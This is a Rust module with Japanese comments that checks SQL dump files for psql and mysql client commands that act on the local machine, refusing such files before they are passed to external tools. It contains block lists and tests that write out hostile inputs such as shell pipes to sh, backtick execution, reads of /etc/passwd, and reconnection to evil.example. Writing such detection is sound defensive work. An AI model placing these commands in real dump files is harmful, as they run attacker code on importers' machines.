//! 外部ツール (psql / mysql) へSQLファイルを流す前の確かめ。
//!
//! psql と mysql クライアントは、SQLの中に書かれた「クライアントの命令」を
//! 手元のPCで実行する (`\!` でシェルのコマンド、`\o |…` でパイプ、
//! `system …` / `source …` など)。受け取ったダンプをそのまま流すと、
//! ファイルを作った人の書いたコマンドが利用者のPCで動く。
//!
//! Quelio内蔵の流し込み (`restore`) は命令を実行せずに飛ばすので、
//! ここで止めるのは外部ツールを使う設定のときだけでよい

use std::io::{BufReader, Read};

use super::split::{Flavor, Item, Splitter};
use crate::query::{backslash_outside_quotes, Dialect};

/// 断るときの文言の頭
const REFUSED: &str = "このSQLファイルには、psql / mysql が手元のPCで実行する命令が含まれているため、外部ツールでは取り込みません";

/// pg_dump が書く、流しても手元では何も起きない psql の命令
const PSQL_SAFE: &[&str] = &[
    "\\restrict",
    "\\unrestrict",
    "\\encoding",
    "\\set",
    "\\unset",
    "\\echo",
    "\\connect",
    "\\c",
];

/// mysql クライアントが文の頭で読む命令のうち、手元に作用するもの
/// (`use` や `charset` は接続の中で閉じているので含めない)
const MYSQL_LOCAL: &[&str] = &["system", "source", "tee", "pager", "edit", "connect"];

/// ファイルを頭から読み、外部ツールで流してよいかを確かめる
pub fn check_file(path: &str, flavor: Flavor) -> Result<(), String> {
    let file = std::fs::File::open(path).map_err(|e| format!("ファイルを読み込めません: {e}"))?;
    check(BufReader::new(file), flavor)
}

/// 読み手から読んで確かめる (試験では文字列を渡す)
pub fn check<R: Read>(src: R, flavor: Flavor) -> Result<(), String> {
    let dialect = match flavor {
        Flavor::Mysql => Dialect::MYSQL,
        Flavor::Pg => Dialect::POSTGRESQL,
        // SQLiteは外部ツールで流さない
        Flavor::Sqlite => return Ok(()),
    };
    let mut sp = Splitter::new(src, flavor);
    while let Some(item) = sp
        .next_item()
        .map_err(|e| format!("ファイルを読み込めません: {e}"))?
    {
        match item {
            Item::Meta { text, line, .. } => {
                if !psql_meta_is_safe(&text) {
                    return Err(refused(line, &text));
                }
            }
            Item::Sql { text, line, .. } => {
                let sql = String::from_utf8_lossy(&text);
                if flavor == Flavor::Mysql {
                    let head = sql
                        .split_whitespace()
                        .next()
                        .unwrap_or("")
                        .to_ascii_lowercase();
                    if MYSQL_LOCAL.contains(&head.as_str()) {
                        return Err(refused(line, &sql));
                    }
                }
                if backslash_outside_quotes(dialect, &sql, flavor == Flavor::Mysql) {
                    return Err(refused(line, &sql));
                }
            }
            // COPY の中身はデータなので、命令としては読まれない
            Item::CopyStart { .. } | Item::CopyData { .. } | Item::CopyEnd { .. } => {}
        }
    }
    Ok(())
}

/// 断る文言 (どこに何があったかを短く添える)
fn refused(line: u64, text: &str) -> String {
    let head: String = text.trim().chars().take(60).collect();
    format!("{REFUSED} ({line}行目: {head})。\nQuelioで取り込む設定にすると、これらの命令は実行せずに飛ばして取り込めます")
}

/**
 * psql の命令のうち、流してよいものか。
 *
 * - 引数の中の `` `…` `` は psql がシェルで実行するので、どの命令でも断る
 * - `\connect` は、別のホストへ同じパスワードでつなぎ直せるので、
 *   データベース名だけを変えるもの (pg_dump -C が書く形) に限る
 */
fn psql_meta_is_safe(text: &str) -> bool {
    if text.contains('`') {
        return false;
    }
    let mut words = text.split_whitespace();
    let cmd = words.next().unwrap_or("");
    if !PSQL_SAFE.contains(&cmd) {
        return false;
    }
    if cmd == "\\connect" || cmd == "\\c" {
        let args: Vec<&str> = words
            .filter(|w| !w.starts_with("-reuse-previous"))
            .collect();
        let lower = text.to_ascii_lowercase();
        return args.len() <= 1
            && !["host", "service", "port", "user", "passfile"]
                .iter()
                .any(|k| lower.contains(k));
    }
    true
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pg(text: &str) -> Result<(), String> {
        check(text.as_bytes(), Flavor::Pg)
    }

    fn my(text: &str) -> Result<(), String> {
        check(text.as_bytes(), Flavor::Mysql)
    }

    #[test]
    fn pg_dumpの普通の出力は通す() {
        let dump = "\\restrict abc\nSET client_encoding = 'UTF8';\n\
            \\connect -reuse-previous=on \"dbname='shop'\"\n\
            CREATE TABLE t (a text);\n\
            COPY t (a) FROM stdin;\nx\\ty\\\\z\n\\.\n\
            SELECT E'\\\\n';\n\\unrestrict abc\n";
        assert_eq!(pg(dump), Ok(()));
    }

    #[test]
    fn psqlで手元に作用する命令は断る() {
        for text in [
            "\\! touch /tmp/x\n",
            "SELECT 1;\n\\o |sh\n",
            "SELECT 1 \\g |sh\n",
            "\\set x `id`\n",
            "\\copy t to program 'sh'\n",
            "\\connect shop evil.example\n",
            "\\c \"host=evil.example dbname=shop\"\n",
            "\\i /etc/passwd\n",
        ] {
            assert!(pg(text).is_err(), "{text}");
        }
    }

    #[test]
    fn mysqldumpの普通の出力は通す() {
        let dump = "-- MySQL dump\n/*!40101 SET NAMES utf8mb4 */;\n\
            DROP TABLE IF EXISTS `t`;\nCREATE TABLE `t` (a text);\n\
            INSERT INTO `t` VALUES ('a\\'b\\\\c'),('x');\nUSE `shop`;\n";
        assert_eq!(my(dump), Ok(()));
    }

    #[test]
    fn mysqlで手元に作用する命令は断る() {
        for text in [
            "\\! touch /tmp/x\n",
            "system touch /tmp/x\n",
            "SELECT 1;\nsource /etc/passwd\n",
            "SELECT 1 \\! id\n;",
            "-- \\! id\nSELECT 1;\n",
            "connect shop evil.example\n",
        ] {
            assert!(my(text).is_err(), "{text}");
        }
    }
}
